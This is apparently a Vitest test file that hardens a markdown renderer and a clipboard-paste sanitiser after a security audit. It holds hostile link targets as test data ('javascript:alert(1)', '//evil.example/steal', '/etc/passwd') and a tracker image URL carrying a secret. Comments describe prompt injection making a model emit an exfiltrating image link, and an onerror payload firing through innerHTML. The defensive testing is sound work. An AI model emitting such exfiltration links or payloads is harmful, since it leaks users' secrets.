import { describe, it, expect } from 'vitest';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import path from 'node:path';
import { renderMarkdown } from '../../shared/markdown.js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const D = path.resolve(__dirname, '../../..');

/**
 * Findings from a probe-driven audit of the hand-rolled renderer. The XSS
 * corpus itself came back clean — every raw tag is entity-escaped before any
 * pass runs — but three things around the edges were wrong, and one paste path
 * parsed attacker-controlled HTML on a live element before sanitising it.
 *
 * These tests RUN the renderer rather than describing it. Where the audit
 * reported an exact bad output, the assertion here is the inverse of it.
 */

describe('code spans are left exactly as written', () => {
  it('does not bold or italicise inside backticks', () => {
    // Was: <code><strong>y</strong></code>
    expect(renderMarkdown('`**y**`')).toContain('<code>**y**</code>');
    expect(renderMarkdown('`**y**`')).not.toContain('<strong>');
    // Was: <code>a<em>b</em>c</code>
    expect(renderMarkdown('`a*b*c`')).toContain('<code>a*b*c</code>');
    expect(renderMarkdown('`a*b*c`')).not.toContain('<em>');
  });

  it('does not turn a markdown link inside backticks into an anchor', () => {
    // Was: <code><a href=…>z</a></code>
    const out = renderMarkdown('`[z](https://a.example)`');
    expect(out).toContain('<code>[z](https://a.example)</code>');
    expect(out).not.toContain('<a ');
  });

  it('still emphasises text OUTSIDE the span on the same line', () => {
    const out = renderMarkdown('**bold** and `code` and *em*');
    expect(out).toContain('<strong>bold</strong>');
    expect(out).toContain('<code>code</code>');
    expect(out).toContain('<em>em</em>');
  });
});

describe('the marks the note editors write', () => {
  it('renders strikethrough and ++underline++ — the strip viewer showed them literally', () => {
    expect(renderMarkdown('~~gone~~ and ++under++')).toContain('<s>gone</s> and <u>under</u>');
  });

  it('leaves them alone inside code', () => {
    expect(renderMarkdown('`++x++ ~~y~~`')).toContain('<code>++x++ ~~y~~</code>');
  });
});

describe('links', () => {
  it('keeps ** inside a URL as part of the URL', () => {
    // Was: href="https://a.example/<strong>b</strong>/x" — a broken link.
    const out = renderMarkdown('[x](https://a.example/**b**/x)');
    expect(out).toContain('href="https://a.example/**b**/x"');
    expect(out).not.toContain('<strong>');
  });

  it('still applies emphasis to the link TEXT', () => {
    const out = renderMarkdown('[**bold**](https://a.example)');
    expect(out).toContain('<a href="https://a.example"');
    expect(out).toContain('<strong>bold</strong>');
  });

  it('restores a code span nested inside link text', () => {
    // A placeholder inside a placeholder — one replace pass would leave the
    // inner \u0000 marker behind. The loop exists for this case.
    const out = renderMarkdown('[see `x`](https://a.example)');
    expect(out).toContain('<a href="https://a.example"');
    expect(out).toContain('<code>x</code>');
  });

  it('renders anything that is not https as plain text, not a dead anchor', () => {
    // These used to become <a> tags that _lockWindowOpen then refused: a link
    // that looks live and does nothing. Text is honest.
    for (const href of ['/etc/passwd', '#frag', '//evil.example/steal', 'javascript:alert(1)', 'data:text/html,x', 'ftp://x']) {
      const out = renderMarkdown(`[x](${href})`);
      expect(out, href).not.toContain('<a ');
      expect(out, href).toContain('x');
    }
  });

  it('keeps https and http links', () => {
    expect(renderMarkdown('[x](https://a.example/p)')).toContain('<a href="https://a.example/p"');
    expect(renderMarkdown('[x](http://a.example/p)')).toContain('<a href="http://a.example/p"');
  });
});

describe('images', () => {
  it('never loads a remote image: it renders a link the user can open (exfiltration)', () => {
    // A prompt injection can make the model write ![](https://evil/?q=<secret>);
    // an <img> would send it with no click (2026-10-05 review).
    const out = renderMarkdown('![p](https://tracker.example/p.gif?q=secret)');
    expect(out).not.toContain('<img');
    expect(out).toContain('<a class="md-img-link" href="https://tracker.example/p.gif?q=secret" target="_blank" rel="noopener noreferrer"');
    expect(out).toContain('>Image: p</a>');
  });

  it('labels an image with no alt text by its host', () => {
    expect(renderMarkdown('![](https://cdn.example/i.png)')).toContain('>Image from cdn.example</a>');
  });

  it('drops a non-http image entirely', () => {
    const out = renderMarkdown('![x](javascript:alert(1))');
    expect(out).not.toContain('<a ');
    expect(out).not.toContain('<img');
  });

  it('does not double-encode the alt text', () => {
    const out = renderMarkdown('![a & b](https://x.example/i.png)');
    expect(out).toContain('Image: a &amp; b');
    expect(out).not.toContain('&amp;amp;');
  });

  it('does not italicise inside the label', () => {
    const out = renderMarkdown('![a*b*c](https://x.example/i.png)');
    expect(out).toContain('Image: a*b*c');
    expect(out).not.toContain('<em>');
  });
});

describe('no placeholder ever leaks into output', () => {
  it('for every nesting shape the passes can produce', () => {
    const corpus = [
      '`a`', '[t](https://x.example)', '![a](https://x.example/i.png)',
      '[see `x` and `y`](https://x.example)', '**[`c`](https://x.example)**',
      '`[a](https://x.example)` [b](https://y.example) `c`',
      '![`alt`](https://x.example/i.png)',
    ];
    for (const md of corpus) {
      expect(renderMarkdown(md), md).not.toContain('\u0000');
    }
  });
});

describe('clipboard HTML is parsed inert before it is cleaned', () => {
  const SRC = readFileSync(path.join(D, 'src/strip/run-command.js'), 'utf8');
  // Strip line comments first: the explanation next to the fix quotes the
  // pattern it replaced, and a test that matches its own commentary is a lie.
  const code = SRC.replace(/^\s*\/\/.*$/gm, '');
  const paste = code.slice(code.indexOf("getData('text/html')"), code.indexOf('clean(temp)'));

  it('uses DOMParser, not innerHTML on a live element', () => {
    // innerHTML on a detached div still instantiates the markup for real, so
    // <img onerror> fired before the allowlist ran. DOMParser gives a document
    // where nothing executes or loads.
    expect(paste).toMatch(/new DOMParser\(\)\.parseFromString\(html, 'text\/html'\)/);
    expect(paste).not.toMatch(/\.innerHTML\s*=\s*html/);
  });

  it('the allowlist cleaner still runs on the parsed tree', () => {
    expect(SRC).toMatch(/const ALLOWED_TAGS = new Set\(/);
    expect(SRC).toMatch(/clean\(temp\);/);
  });
});
